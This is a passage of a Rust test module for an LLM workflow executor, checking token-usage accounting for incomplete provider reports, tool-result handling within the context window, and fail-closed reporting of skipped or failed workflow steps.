                llm_calls: 2,
                unmetered_llm_calls: 0,
                ..Default::default()
            },
            stop_reason: None,
        };
        assert_eq!(
            workflow_completion_line(&res),
            "Workflow completed successfully in 420ms"
        );

        res.telemetry.unmetered_llm_calls = 1;
        let qualified = workflow_completion_line(&res);
        assert!(
            qualified.contains("Workflow completed in 420ms")
                && qualified.contains("token accounting unverified on 1 LLM call(s)"),
            "expected qualified completion line, got: {qualified}"
        );
    }

    #[tokio::test]
    #[allow(clippy::await_holding_lock)]
    async fn workflow_llm_handler_latches_omitted_fields_and_keeps_fitting_tool_results_whole() {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};

        // 1. Live omitted `total_tokens` (`{"prompt_tokens":20,"completion_tokens":10}`)
        // retains 20/10/30 in telemetry AND latches `unmetered_llm_calls` so step 2 stops under `max_tokens`.
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let endpoint = format!("http://{}/v1", listener.local_addr().unwrap());
        let server_task = tokio::spawn(async move {
            let (mut sock, _) = listener.accept().await.unwrap();
            let mut buf = [0u8; 8192];
            let _ = sock.read(&mut buf).await.unwrap();
            let body = r#"{"id":"x","object":"chat.completion","created":0,"model":"mock-model","choices":[{"index":0,"message":{"role":"assistant","content":"first step done"},"finish_reason":"stop"}],"usage":{"prompt_tokens":20,"completion_tokens":10}}"#;
            let wire = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                body.len(),
                body
            );
            sock.write_all(wire.as_bytes()).await.unwrap();
        });

        let mut cfg = Config {
            endpoint,
            model: "mock-model".to_string(),
            ..Default::default()
        };
        cfg.retry.max_retries = 0;
        let client = std::sync::Arc::new(crate::api::ApiClient::new(&cfg).unwrap());
        let mut exec = WorkflowExecutor::new_with_config(&cfg.safety).with_async_llm_handler(
            build_workflow_llm_handler_with_safety(client, cfg.model.clone(), &cfg.safety),
        );
        exec.load_yaml(
            r#"
name: cap_omitted_total
max_tokens: 500
steps:
  - { id: s1, name: S1, type: llm, prompt: hello }
  - { id: s2, name: S2, type: llm, prompt: should_not_run }
"#,
        )
        .unwrap();
        let dir = tempfile::tempdir().unwrap();
        let res = exec
            .execute(
                "cap_omitted_total",
                HashMap::new(),
                dir.path().to_path_buf(),
            )
            .await
            .unwrap();
        server_task.await.unwrap();

        assert_eq!(res.status, WorkflowStatus::Failed);
        assert_eq!(res.telemetry.prompt_tokens, 20);
        assert_eq!(res.telemetry.completion_tokens, 10);
        assert_eq!(res.telemetry.total_tokens, 30);
        assert_eq!(res.telemetry.unmetered_llm_calls, 1);
        assert!(!res.step_results.contains_key("s2"));

        // 2. SWL tool result > half context window (~19k tokens on a 32,768 window, max_tokens=4,096)
        // stays whole when the filled request still fits inside `context_length`.
        let _g = crate::test_support::ExecGuard::hold();
        let _tok = crate::token_count::IsolatedTokenizerGuard::isolate_for_test(Some("mock-model"));
        let tool_dir = tempfile::tempdir().unwrap();
        let over_half_file = tool_dir.path().join("over_half.txt");
        let over_half_content = (1..=2_600)
            .map(|i| format!("KEEP_WHOLE_LINE_{i} alpha beta"))
            .collect::<Vec<_>>()
            .join("\n");
        std::fs::write(&over_half_file, &over_half_content).unwrap();

        let mock_server = crate::testing::mock_api::MockLlmServer::builder()
            .with_tool_calls(vec![crate::testing::mock_api::MockToolCall {
                id: "call_fit".to_string(),
                name: "file_read".to_string(),
                arguments: serde_json::json!({ "path": over_half_file }).to_string(),
            }])
            .with_response("INSPECTED_WHOLE")
            .build()
            .await;
        let mut fit_cfg = Config {
            endpoint: format!("{}/v1", mock_server.url()),
            model: "mock-model".to_string(),
            context_length: 32_768,
            max_tokens: 4_096,
            ..Default::default()
        };
        fit_cfg.retry.max_retries = 0;
        fit_cfg.safety.allowed_paths = vec!["/**".to_string()];

        let fit_client = std::sync::Arc::new(crate::api::ApiClient::new(&fit_cfg).unwrap());
        let handler = build_workflow_llm_handler_with_safety(
            fit_client,
            fit_cfg.model.clone(),
            &fit_cfg.safety,
        );
        let root = crate::tools::workspace_root::WorkspaceRoot::fixed(tool_dir.path());
        let fit_out = crate::tools::workspace_root::scope(
            root,
            handler(
                "SWL agent: reader\n\nRequested tools: file_read\n\nRead file.",
                &[],
            ),
        )
        .await
        .unwrap();
        assert_eq!(fit_out.content, "INSPECTED_WHOLE");
        let captured = mock_server.captured_request_bodies().await;
        assert_eq!(captured.len(), 2);
        assert!(
            !captured[1].contains("[SUMMARY —") && captured[1].contains("KEEP_WHOLE_LINE_2600"),
            "tool result fitting in 32k window must not spill at half-window (16k)"
        );
        mock_server.stop().await;
    }

    #[tokio::test]
    async fn live_wire_zero_total_tokens_with_nonzero_components_latches_unmetered_on_workflow_path(
    ) {
        let _tok = crate::token_count::IsolatedTokenizerGuard::isolate_for_test(Some("mock-model"));
        let server = crate::testing::mock_api::MockLlmServer::builder()
            .with_usage(30, 20, 0)
            .with_response("WIRE_PARTIAL_OK")
            .build()
            .await;
        let mut cfg = Config {
            endpoint: format!("{}/v1", server.url()),
            model: "mock-model".to_string(),
            context_length: 32_768,
            max_tokens: 1_024,
            ..Default::default()
        };
        cfg.retry.max_retries = 0;

        let client = std::sync::Arc::new(crate::api::ApiClient::new(&cfg).unwrap());
        let (resp, meta) = client
            .chat_with_meta(
                vec![crate::api::types::Message::user("hello")],
                None,
                crate::api::ThinkingMode::Disabled,
            )
            .await
            .unwrap();
        assert_eq!(meta.prompt_tokens, Some(30));
        assert_eq!(meta.completion_tokens, Some(20));
        assert_eq!(
            meta.total_tokens, None,
            "wire total_tokens: 0 must not be rewritten into metadata Some(50)"
        );
        assert!(
            !meta.has_complete_provider_token_usage(&resp.usage),
            "wire total_tokens: 0 must not report complete provider token usage"
        );

        let handler =
            build_workflow_llm_handler_with_safety(client, cfg.model.clone(), &cfg.safety);
        let out = handler("Say ok.", &[]).await.unwrap();
        assert!(
            out.has_unmetered_rounds,
            "workflow handler must latch has_unmetered_rounds on wire total_tokens: 0"
        );
        assert_eq!(
            out.usage,
            Some(LlmTokenUsage {
                prompt_tokens: 30,
                completion_tokens: 20,
                total_tokens: 50,
            })
        );
        server.stop().await;
    }

    #[tokio::test]
    async fn workflow_partial_zero_total_and_round2_failures_preserve_usage_and_report_honestly() {
        // 1. Direct `workflow_llm_output_from_response` preserves `30/20/0` with `has_unmetered_rounds = true`.
        let mut partial_resp = crate::api::ChatResponse {
            model: "mock-model".to_string(),
            choices: vec![crate::api::types::Choice {
                index: 0,
                message: crate::api::types::Message::assistant("partial answer"),
                reasoning_content: None,
                finish_reason: Some("stop".to_string()),
                logprobs: None,
            }],
            ..Default::default()
        };
        partial_resp.usage.prompt_tokens = 30;
        partial_resp.usage.completion_tokens = 20;
        partial_resp.usage.total_tokens = 0;
        let partial_out =
            workflow_llm_output_from_response(partial_resp).expect("partial usage output");
        assert_eq!(
            partial_out.usage,
            Some(LlmTokenUsage {
                prompt_tokens: 30,
                completion_tokens: 20,
                total_tokens: 0,
            })
        );
        assert!(partial_out.has_unmetered_rounds);

        // 2. Uncapped vs capped YAML workflow on wire `30/20/0`:
        let wire_30_20_0 = crate::testing::mock_api::MockLlmServer::builder()
            .with_usage(30, 20, 0)
            .with_default_response(crate::testing::mock_api::MockResponse::Text(
                "STEP_OK".to_string(),
            ))
            .build()
            .await;
        let mut cfg = Config {
            endpoint: format!("{}/v1", wire_30_20_0.url()),
            model: "mock-model".to_string(),
            ..Default::default()
        };
        cfg.retry.max_retries = 0;

        let dir = tempfile::tempdir().unwrap();
        let uncapped_client = std::sync::Arc::new(crate::api::ApiClient::new(&cfg).unwrap());
        let mut uncapped_exec = WorkflowExecutor::new_with_config(&cfg.safety)
            .with_async_llm_handler(build_workflow_llm_handler_with_safety(
                uncapped_client,
                cfg.model.clone(),
                &cfg.safety,
            ));
        uncapped_exec
            .load_yaml(
                r#"
name: uncapped_30_20_0
steps:
  - { id: s1, name: S1, type: llm, prompt: hello }
"#,
            )
            .unwrap();
        let uncapped_res = uncapped_exec
            .execute("uncapped_30_20_0", HashMap::new(), dir.path().to_path_buf())
            .await
            .unwrap();
        assert_eq!(uncapped_res.status, WorkflowStatus::Completed);
        assert_eq!(uncapped_res.telemetry.prompt_tokens, 30);
        assert_eq!(uncapped_res.telemetry.completion_tokens, 20);
        assert_eq!(uncapped_res.telemetry.measured_tokens(), 50);
        assert_eq!(uncapped_res.telemetry.unmetered_llm_calls, 1);
        let uncapped_tokens_line = workflow_tokens_line(&uncapped_res.telemetry);
        assert!(
            uncapped_tokens_line.contains("30 in / 20 out / 50 known total")
                && !uncapped_tokens_line.contains("reported no token usage"),
            "partial tokens must not be described as no token usage: {uncapped_tokens_line}"
        );

        let capped_client = std::sync::Arc::new(crate::api::ApiClient::new(&cfg).unwrap());
        let mut capped_exec = WorkflowExecutor::new_with_config(&cfg.safety)
            .with_async_llm_handler(build_workflow_llm_handler_with_safety(
                capped_client,
                cfg.model.clone(),
                &cfg.safety,
            ));
        capped_exec
            .load_yaml(
                r#"
name: capped_30_20_0
max_tokens: 500
steps:
  - { id: s1, name: S1, type: llm, prompt: hello }
  - { id: s2, name: S2, type: llm, prompt: must_not_run }
"#,
            )
            .unwrap();
        let capped_res = capped_exec
            .execute("capped_30_20_0", HashMap::new(), dir.path().to_path_buf())
            .await
            .unwrap();
        assert_eq!(capped_res.status, WorkflowStatus::Failed);
        assert!(!capped_res.step_results.contains_key("s2"));
        assert_eq!(capped_res.telemetry.prompt_tokens, 30);
        assert_eq!(capped_res.telemetry.completion_tokens, 20);
        assert_eq!(capped_res.telemetry.measured_tokens(), 50);
        assert_eq!(capped_res.telemetry.unmetered_llm_calls, 1);
        let stop_msg = capped_res
            .stop_reason
            .as_ref()
            .expect("stop_reason")
            .to_string();
        assert!(
            stop_msg.contains("50 known tokens used") && !stop_msg.contains("measured tokens used"),
            "incomplete budget stop must not claim measured tokens used: {stop_msg}"
        );
        wire_30_20_0.stop().await;

        // 3. Round-2 API failure after a billed Round-1 tool call preserves Round-1 usage.
        let sample_file = dir.path().join("sample.txt");
        std::fs::write(&sample_file, "round-1 tool data\n").unwrap();
        let round2_fail_srv = crate::testing::mock_api::MockLlmServer::builder()
            .with_usage(40, 15, 55)
            .with_tool_calls(vec![crate::testing::mock_api::MockToolCall {
                id: "call_r1".to_string(),
                name: "file_read".to_string(),
                arguments: serde_json::json!({ "path": sample_file }).to_string(),
            }])
            .with_default_response(crate::testing::mock_api::MockResponse::Error {
                status: 500,
                body: r#"{"error":"round 2 upstream failure"}"#.to_string(),
            })
            .build()
            .await;

        let mut r2_cfg = Config {
            endpoint: format!("{}/v1", round2_fail_srv.url()),
            model: "mock-model".to_string(),
            ..Default::default()
        };
        r2_cfg.retry.max_retries = 0;
        r2_cfg.safety.allowed_paths = vec!["/**".to_string()];

        let r2_client = std::sync::Arc::new(crate::api::ApiClient::new(&r2_cfg).unwrap());
        let mut r2_exec = WorkflowExecutor::new_with_config(&r2_cfg.safety).with_async_llm_handler(
            build_workflow_llm_handler_with_safety(r2_client, r2_cfg.model.clone(), &r2_cfg.safety),
        );
        r2_exec
            .load_yaml(
                r#"
name: round2_failure_preserves_round1
max_tokens: 500
steps:
  - id: tool_step
    name: ToolStep
    type: llm
    prompt: "Read sample.txt and summarize."
    tools: [file_read]
"#,
            )
            .unwrap();
        let root = crate::tools::workspace_root::WorkspaceRoot::fixed(dir.path());
        let r2_res = crate::tools::workspace_root::scope(
            root,
            r2_exec.execute(
                "round2_failure_preserves_round1",
                HashMap::new(),
                dir.path().to_path_buf(),
            ),
        )
        .await
        .unwrap();
        assert_eq!(r2_res.status, WorkflowStatus::Failed);
        assert_eq!(r2_res.telemetry.llm_calls, 1);
        assert_eq!(r2_res.telemetry.prompt_tokens, 40);
        assert_eq!(r2_res.telemetry.completion_tokens, 15);
        assert_eq!(r2_res.telemetry.total_tokens, 55);
        assert_eq!(r2_res.telemetry.unmetered_llm_calls, 1);
        let r2_tokens_line = workflow_tokens_line(&r2_res.telemetry);
        assert!(
            r2_tokens_line.contains("40 in / 15 out / 55 known total")
                && !r2_tokens_line.contains("reported no token usage"),
            "round-2 failure must preserve round-1 usage in workflow_tokens_line: {r2_tokens_line}"
        );
        round2_fail_srv.stop().await;
    }

    #[tokio::test]
    async fn workflow_llm_w5_rejects_under_sum_zero_prompt_failed_floor_and_empty_attempts() {
        // 1. Live wire `30/20/40` (raw total < prompt + completion) and `0/20/20` (zero prompt)
        // must NOT be booked as W5 cap-complete: `has_unmetered_rounds` latches true,
        // `unmetered_llm_calls == 1`, capped workflow stops before step 2,
        // `workflow_tokens_line` prints `known total (incomplete; ...)`, and
        // `stop_reason` never claims `measured tokens used`.
        for (label, p, c, t, expected_known) in [
            ("under_sum_30_20_40", 30u32, 20u32, 40u32, 50u64),
            ("zero_prompt_0_20_20", 0u32, 20u32, 20u32, 20u64),
        ] {
            let srv = crate::testing::mock_api::MockLlmServer::builder()
                .with_usage(p, c, t)
                .with_default_response(crate::testing::mock_api::MockResponse::Text(
                    "STEP_OK".to_string(),
                ))
                .build()
                .await;
            let mut cfg = Config {
                endpoint: format!("{}/v1", srv.url()),
                model: "mock-model".to_string(),
                ..Default::default()
            };
            cfg.retry.max_retries = 0;

            let dir = tempfile::tempdir().unwrap();
            let client = std::sync::Arc::new(crate::api::ApiClient::new(&cfg).unwrap());
            let mut exec = WorkflowExecutor::new_with_config(&cfg.safety).with_async_llm_handler(
                build_workflow_llm_handler_with_safety(client, cfg.model.clone(), &cfg.safety),
            );
            exec.load_yaml(
                r#"
name: capped_w5_incomplete
max_tokens: 500
steps:
  - { id: s1, name: S1, type: llm, prompt: hello }
  - { id: s2, name: S2, type: llm, prompt: must_not_run }
"#,
            )
            .unwrap();
            let res = exec
                .execute(
                    "capped_w5_incomplete",
                    HashMap::new(),
                    dir.path().to_path_buf(),
                )
                .await
                .unwrap();

            assert_eq!(res.status, WorkflowStatus::Failed, "{label}");
            assert!(!res.step_results.contains_key("s2"), "{label}");
            assert_eq!(res.telemetry.unmetered_llm_calls, 1, "{label}");
            assert_eq!(res.telemetry.measured_tokens(), expected_known, "{label}");

            let tokens_line = workflow_tokens_line(&res.telemetry);
            assert!(
                tokens_line.contains(&format!("{expected_known} known total"))
                    && tokens_line.contains("incomplete"),
                "{label}: expected incomplete known total line, got: {tokens_line}"
            );
            assert!(
                !tokens_line.ends_with(&format!("{expected_known} total")),
                "{label}: must not print unqualified total: {tokens_line}"
            );

            let stop_msg = res.stop_reason.as_ref().expect("stop_reason").to_string();
            assert!(
                stop_msg.contains(&format!("{expected_known} known tokens used"))
                    && stop_msg.contains("incomplete")
                    && !stop_msg.contains("measured tokens used"),
                "{label}: budget stop reason must not call figure measured: {stop_msg}"
            );
            srv.stop().await;
        }

        // 2. Floor-failed `30/20/50` (`prompt_floor_verified == Some(false)`) and empty
        // `completed_attempts` must also reject cap-completeness and mark the call unmetered.
        let usage_30_20_50 = crate::api::types::Usage {
            prompt_tokens: 30,
            completion_tokens: 20,
            total_tokens: 50,
            ..Default::default()
        };
        let meta_ok = crate::api::types::ChatMetadata {
            prompt_tokens: Some(30),
            completion_tokens: Some(20),
            total_tokens: Some(50),
            prompt_floor_verified: Some(true),
            ..Default::default()
        };
        assert!(
            !meta_ok.is_w5_cap_complete(&usage_30_20_50, &[]),
            "empty completed_attempts must never satisfy W5 cap-complete"
        );

        let floor_failed_meta = crate::api::types::ChatMetadata {
            prompt_floor_verified: Some(false),
            ..meta_ok
        };
        let floor_failed_attempt = crate::api::usage::UsageAttempt {
            model: "mock-model".to_string(),
            outcome: crate::api::usage::AttemptOutcome::Completed,
            http_status: Some(200),
            usage: Some(usage_30_20_50.clone()),
            reported_fields: crate::api::usage::UsageCoverage::all(),
            estimated_usage: None,
            raw_usage: Some(usage_30_20_50.clone()),
            raw_snapshots: Vec::new(),
            expected_prompt_floor: Some(1500),
            prompt_floor_verified: Some(false),
        };
        assert!(
            !floor_failed_meta.is_w5_cap_complete(&usage_30_20_50, &[&floor_failed_attempt]),
            "floor-failed 30/20/50 must fail W5 cap-completeness"
        );

        let floor_resp = crate::api::ChatResponse {
            model: "mock-model".to_string(),
            choices: vec![crate::api::types::Choice {
                index: 0,
                message: crate::api::types::Message::assistant("ok"),
                reasoning_content: None,
                finish_reason: Some("stop".to_string()),
                logprobs: None,
            }],
            usage: usage_30_20_50,
            ..Default::default()
        };
        let floor_out = workflow_llm_output_from_response_with_meta(floor_resp, &floor_failed_meta)
            .expect("floor-failed output");
        assert!(
            floor_out.has_unmetered_rounds,
            "floor-failed 30/20/50 must set has_unmetered_rounds = true"
        );

        let mut floor_exec = WorkflowExecutor::new()
            .with_llm_handler(move |_p: &str, _c: &[String]| Ok(floor_out.clone()));
        floor_exec
            .load_yaml(
                r#"
name: capped_floor_fail
max_tokens: 500
steps:
  - { id: s1, name: S1, type: llm, prompt: hello }
  - { id: s2, name: S2, type: llm, prompt: must_not_run }
"#,
            )
            .unwrap();
        let dir = tempfile::tempdir().unwrap();
        let floor_res = floor_exec
            .execute(
                "capped_floor_fail",
                HashMap::new(),
                dir.path().to_path_buf(),
            )
            .await
            .unwrap();
        assert_eq!(floor_res.status, WorkflowStatus::Failed);
        assert!(!floor_res.step_results.contains_key("s2"));
        assert_eq!(floor_res.telemetry.unmetered_llm_calls, 1);
        let floor_line = workflow_tokens_line(&floor_res.telemetry);
        assert!(
            floor_line.contains("50 known total") && floor_line.contains("incomplete"),
            "{floor_line}"
        );
        let floor_stop = floor_res
            .stop_reason
            .as_ref()
            .expect("stop_reason")
            .to_string();
        assert!(
            floor_stop.contains("50 known tokens used")
                && !floor_stop.contains("measured tokens used"),
            "{floor_stop}"
        );
    }

    #[tokio::test]
    async fn workflow_completion_line_qualifies_partial_loop_skips() {
        let yaml = r#"
name: partial_loop_skip_wf
description: Loop where one iteration completes and another is skipped
steps:
  - id: run_loop
    name: Run loop
    type: loop
    for: item
    in: "ok, fail"
    do:
      - gate
      - body
  - id: gate
    name: Optional gate
    type: shell
    command: "test ${item} = ok"
    required: false
  - id: body
    name: Optional body depending on gate
    type: log
    message: "ran ${item}"
    depends_on: [gate]
    required: false
  - id: check_body_success
    name: Check success(body) and success(run_loop)
    type: condition
    if: "success(body)"
    then: [on_clean]
    else: [check_loop_success]
  - id: check_loop_success
    name: Check success(run_loop)
    type: condition
    if: "success(run_loop)"
    then: [on_clean]
    else: [on_not_clean]
  - id: on_clean
    name: Clean branch
    type: log
    message: "falsely_clean"
    required: false
  - id: on_not_clean
    name: Non-clean branch
    type: log
    message: "detected_skipped_iteration"
"#;
        let dir = tempfile::tempdir().unwrap();
        let mut exec = WorkflowExecutor::new();
        exec.load_yaml(yaml).unwrap();
        let result = exec
            .execute(
                "partial_loop_skip_wf",
                HashMap::new(),
                dir.path().to_path_buf(),
            )
            .await
            .unwrap();

        assert_eq!(result.status, WorkflowStatus::CompletedWithSkips);
        assert!(!result.status.is_success());
        assert!(!result.is_success());
        assert!(!result.is_fully_completed());
        assert!(result.is_terminal_ok());
        assert!(!result.is_terminal_ok_for_mode(false));
        assert!(
            verify_live_workflow_completion("partial_loop_skip_wf", &result).is_err(),
            "live workflow completion verifier must fail closed when optional gate@1 failed"
        );
        assert_eq!(
            result.step_results["body@0"].status,
            crate::workflows::StepStatus::Completed
        );
        assert_eq!(
            result.step_results["body@1"].status,
            crate::workflows::StepStatus::Skipped
        );
        assert_eq!(
            result.step_results["body"].status,
            crate::workflows::StepStatus::Skipped,
            "mixed completed+skipped loop body must NOT settle as StepStatus::Completed"
        );
        assert_eq!(
            result.step_results["run_loop"].status,
            crate::workflows::StepStatus::Skipped,
            "parent loop step must NOT settle as StepStatus::Completed when any iteration was skipped"
        );
        assert!(!result.step_results.contains_key("on_clean"));
        assert_eq!(
            result.step_results["on_not_clean"].status,
            crate::workflows::StepStatus::Completed
        );

        let line = workflow_completion_line(&result);
        assert!(
            line.starts_with("Workflow failed in ")
                && line.contains("1 step(s) failed")
                && !line.contains("Workflow completed"),
            "workflow_completion_line must report failure (never 'Workflow completed') when an optional loop step failed: {line}"
        );
        assert!(
            !line.contains("steps finished"),
            "workflow_completion_line must not claim steps finished when failures/skips occurred: {line}"
        );
        assert!(
            line.contains("1 loop iteration(s) skipped"),
            "expected skipped-iteration caveat in completion line: {line}"
        );
    }

    #[tokio::test]
    async fn workflow_completion_line_emits_both_loop_iteration_and_top_level_step_skips() {
        let yaml = r#"
name: mixed_loop_and_top_skip_wf
description: Loop with skipped iteration plus distinct top-level skipped step
steps:
  - id: run_loop
    name: Run loop
    type: loop
    for: item
    in: "ok, fail"
    do:
      - gate
      - body
  - id: gate
    name: Optional gate
    type: shell
    command: "test ${item} = ok"
    required: false
  - id: body
    name: Optional body
    type: log
    message: "ran ${item}"
    depends_on: [gate]
    required: false
  - id: top_gate
    name: Failing optional top gate
    type: shell
    command: "test no = yes"
    required: false
  - id: top_dependent
    name: Skipped top-level step
    type: log
    message: "must_be_skipped"
    depends_on: [top_gate]
    required: false
"#;
        let dir = tempfile::tempdir().unwrap();
        let mut exec = WorkflowExecutor::new();
        exec.load_yaml(yaml).unwrap();
        let result = exec
            .execute(
                "mixed_loop_and_top_skip_wf",
                HashMap::new(),
                dir.path().to_path_buf(),
            )
            .await
            .unwrap();

        assert_eq!(result.status, WorkflowStatus::CompletedWithSkips);
        assert!(!result.status.is_success());
        assert!(!result.is_success());
        assert!(!result.is_fully_completed());
        assert!(result.is_terminal_ok());
        assert!(!result.is_terminal_ok_for_mode(false));
        assert!(
            verify_live_workflow_completion("mixed_loop_and_top_skip_wf", &result).is_err(),
            "live workflow completion verifier must fail closed when optional steps failed"
        );
        assert_eq!(
            result.step_results["body@1"].status,
            crate::workflows::StepStatus::Skipped
        );
        assert_eq!(
            result.step_results["top_dependent"].status,
            crate::workflows::StepStatus::Skipped
        );

        let line = workflow_completion_line(&result);
        assert!(
            line.starts_with("Workflow failed in ")
                && line.contains("2 step(s) failed")
                && line.contains("1 loop iteration(s) skipped")
                && line.contains("1 step(s) skipped")
                && !line.contains("steps finished")
                && !line.contains("Workflow completed"),
            "expected failed summary with failed-step, loop-iteration, and top-level skip caveats without 'Workflow completed': {line}"
        );

        let dry_verdict = verify_swl_dry_run_completion("mixed_loop_and_top_skip_wf", &result);
        assert!(
            dry_verdict.is_err(),
            "SWL dry-run verifier must exit non-zero when skips occurred: {dry_verdict:?}"
        );
    }

    #[test]
    fn swl_dry_run_completion_fails_closed_on_non_completed_status_or_skips() {
        let dry_preview = crate::workflows::WorkflowResult {
            workflow_name: "clean_swl".to_string(),
            run_id: None,
            status: WorkflowStatus::DryRun,
            step_results: HashMap::new(),
            outputs: HashMap::new(),
            duration_ms: 15,
            logs: std::collections::VecDeque::new(),
            telemetry: crate::workflows::WorkflowTelemetry::default(),
            stop_reason: None,
        };
        assert!(!dry_preview.status.is_success());
        assert!(!dry_preview.is_success());
        assert!(!dry_preview.is_fully_completed());
        assert!(!dry_preview.is_terminal_ok());
        assert!(dry_preview.is_terminal_ok_for_mode(true));
        assert!(!crate::swl::ExecutionStatus::DryRun.is_completed());
        assert!(crate::swl::ExecutionStatus::Completed.is_completed());
        let dry_line = workflow_completion_line(&dry_preview);
        assert_eq!(
            dry_line,
            "Workflow dry-run preview (no steps or guardrails executed) in 15ms"
        );
        let ok_swl = verify_swl_dry_run_completion("clean_swl", &dry_preview)
            .expect("clean DryRun preview with no failed steps or stop_reason must succeed");
        assert_eq!(ok_swl, dry_line);
        let ok_yaml = verify_workflow_dry_run_completion("YAML", "clean_yaml", &dry_preview)
            .expect("clean YAML DryRun preview with no failed steps or stop_reason must succeed");
        assert_eq!(ok_yaml, dry_line);

        // Live verifier must reject DryRun status non-zero.
        assert!(
            verify_live_workflow_completion("clean_swl", &dry_preview).is_err(),
            "live execution must reject WorkflowStatus::DryRun"
        );

        // DryRun status with any failed step (even optional) or stop_reason must fail closed.
        let mut dry_with_failed_step = dry_preview.clone();
        dry_with_failed_step.step_results.insert(
            "opt_bad".to_string(),
            crate::workflows::StepResult {
                step_id: "opt_bad".to_string(),
                status: crate::workflows::StepStatus::Failed,
                output: None,
                error: Some("forbidden dry-run command".to_string()),
                duration_ms: 0,
                retry_count: 0,
            },
        );
        let failed_step_err = verify_swl_dry_run_completion("clean_swl", &dry_with_failed_step)
            .expect_err("DryRun with a failed step must exit non-zero");
        assert!(failed_step_err
            .to_string()
            .contains("opt_bad: forbidden dry-run command"));
        assert!(
            verify_workflow_dry_run_completion("YAML", "clean_yaml", &dry_with_failed_step)
                .is_err()
        );

        let mut dry_with_stop_reason = dry_preview.clone();
        dry_with_stop_reason.stop_reason =
            Some(crate::workflows::WorkflowStopReason::WallClockBudget {
                max_wall_secs: 1,
                elapsed_ms: 1500,
            });
        assert!(verify_swl_dry_run_completion("clean_swl", &dry_with_stop_reason).is_err());

        // Even a synthetic Completed result passed to verify_swl_dry_run_completion must fail closed.
        let mut synthetic_completed = dry_preview.clone();
        synthetic_completed.status = WorkflowStatus::Completed;
        assert!(verify_swl_dry_run_completion("clean_swl", &synthetic_completed).is_err());

        // Non-DryRun statuses (Paused / Cancelled) must fail closed.
        for bad_status in [WorkflowStatus::Paused, WorkflowStatus::Cancelled] {
            let mut non_completed = dry_preview.clone();
            non_completed.status = bad_status;
            let err = verify_swl_dry_run_completion("clean_swl", &non_completed)
                .expect_err("non-DryRun SWL dry-run status must exit non-zero");
            assert!(
                err.to_string().contains("ended with status"),
                "unexpected error: {err}"
            );
        }

        // Live CompletedWithSkips passed to dry-run verifier must fail closed.
        // Live verifier ALSO fails closed when 0 steps actually completed (only DryRun/Skipped),
        // and accepts CompletedWithSkips only when >= 1 live step completed cleanly and stop_reason is None.
        let mut with_iter_skip = dry_preview.clone();
        with_iter_skip.status = WorkflowStatus::CompletedWithSkips;
        with_iter_skip.step_results.insert(
            "body@0".to_string(),
            crate::workflows::StepResult {
                step_id: "body".to_string(),
                status: crate::workflows::StepStatus::Skipped,
                output: None,
                error: Some("dep skipped".to_string()),
                duration_ms: 0,
                retry_count: 0,
            },
        );
        let skip_err = verify_swl_dry_run_completion("clean_swl", &with_iter_skip)
            .expect_err("SWL dry-run with live CompletedWithSkips status must exit non-zero");
        assert!(
            skip_err.to_string().contains("1 loop iteration(s) skipped"),
            "unexpected skip error: {skip_err}"
        );
        let zero_completed_err = verify_live_workflow_completion("clean_swl", &with_iter_skip)
            .expect_err("live CompletedWithSkips with 0 completed steps must fail closed");
        assert!(
            zero_completed_err.to_string().contains("0 steps completed"),
            "unexpected zero-completed error: {zero_completed_err}"
        );

        with_iter_skip.step_results.insert(
            "setup".to_string(),
            crate::workflows::StepResult {
                step_id: "setup".to_string(),
                status: crate::workflows::StepStatus::Completed,
                output: None,
                error: None,
                duration_ms: 1,
                retry_count: 0,
            },
        );
        assert!(verify_live_workflow_completion("clean_swl", &with_iter_skip).is_ok());
        with_iter_skip.stop_reason = Some(crate::workflows::WorkflowStopReason::ToolCallBudget {
            max_tool_calls: 1,
            used_tool_calls: 1,
        });
        assert!(verify_live_workflow_completion("clean_swl", &with_iter_skip).is_err());
    }

    #[tokio::test]
    async fn required_empty_and_all_skipped_loops_fail_closed_while_optional_empty_loop_is_partial()
    {
        use crate::workflows::{WorkflowExecutor, WorkflowStatus};

        let tmp = tempfile::tempdir().unwrap();
        let yaml = r#"
name: req_empty_loop_wf
steps:
  - id: empty_loop
    name: Required empty loop
    type: loop
    for: item
    in: ""
    do: [body]
  - id: body
    name: Body
    type: log
    message: "item=${item}"
---
name: req_all_skipped_loop_wf
steps:
  - id: skipped_upstream
    name: Unexecuted branch holder
    type: condition
    if: "false"
    then: [unmet_dep]
  - id: unmet_dep
    name: Unmet dependency
    type: log
    message: "never"
    required: false
  - id: req_loop
    name: Required loop whose every iteration skips
    type: loop
    for: item
    in: "a, b"
    do: [opt_body]
  - id: opt_body
    name: Optional body blocked on unmet_dep
    type: log
    message: "item=${item}"
    depends_on: [unmet_dep]
    required: false
---
name: opt_empty_loop_partial_wf
steps:
  - id: setup
    name: Completed setup step
    type: log
    message: "setup ok"
  - id: opt_empty_loop
    name: Optional empty loop
    type: loop
    for: item
    in: ""
    do: [body]
    required: false
  - id: body
    name: Body
    type: log
    message: "never"
    required: false
---
name: opt_empty_loop_only_wf
steps:
  - id: opt_empty_loop
    name: Optional empty loop with zero other steps
    type: loop
    for: item
    in: ""
    do: [body]
    required: false
  - id: body
    name: Body
    type: log
    message: "never"
    required: false
"#;
        let mut exec = WorkflowExecutor::new();
        for doc in yaml.split("\n---\n") {
            exec.load_yaml(doc).unwrap();
        }

        // 1. Required loop over empty list -> Failed, non-zero CLI verdict, never prints success.
        let r_empty = exec
            .execute(
                "req_empty_loop_wf",
                HashMap::new(),
                tmp.path().to_path_buf(),
            )
            .await
            .unwrap();
        assert_eq!(r_empty.status, WorkflowStatus::Failed);
        assert!(!r_empty.is_terminal_ok_for_mode(false));
        assert!(verify_live_workflow_completion("req_empty_loop_wf", &r_empty).is_err());
        let line_empty = workflow_completion_line(&r_empty);
        assert!(
            line_empty.starts_with("Workflow failed in "),
            "{line_empty}"
        );
        assert!(!line_empty.contains("Workflow completed"), "{line_empty}");

        // 2. Required loop whose iterations were all skipped -> Failed, non-zero CLI verdict.
        let r_all_skip = exec
            .execute(
                "req_all_skipped_loop_wf",
                HashMap::new(),
                tmp.path().to_path_buf(),
            )
            .await
            .unwrap();
        assert_eq!(r_all_skip.status, WorkflowStatus::Failed);
        assert!(!r_all_skip.is_terminal_ok_for_mode(false));
        assert!(verify_live_workflow_completion("req_all_skipped_loop_wf", &r_all_skip).is_err());
        let line_all_skip = workflow_completion_line(&r_all_skip);
        assert!(
            line_all_skip.starts_with("Workflow failed in "),
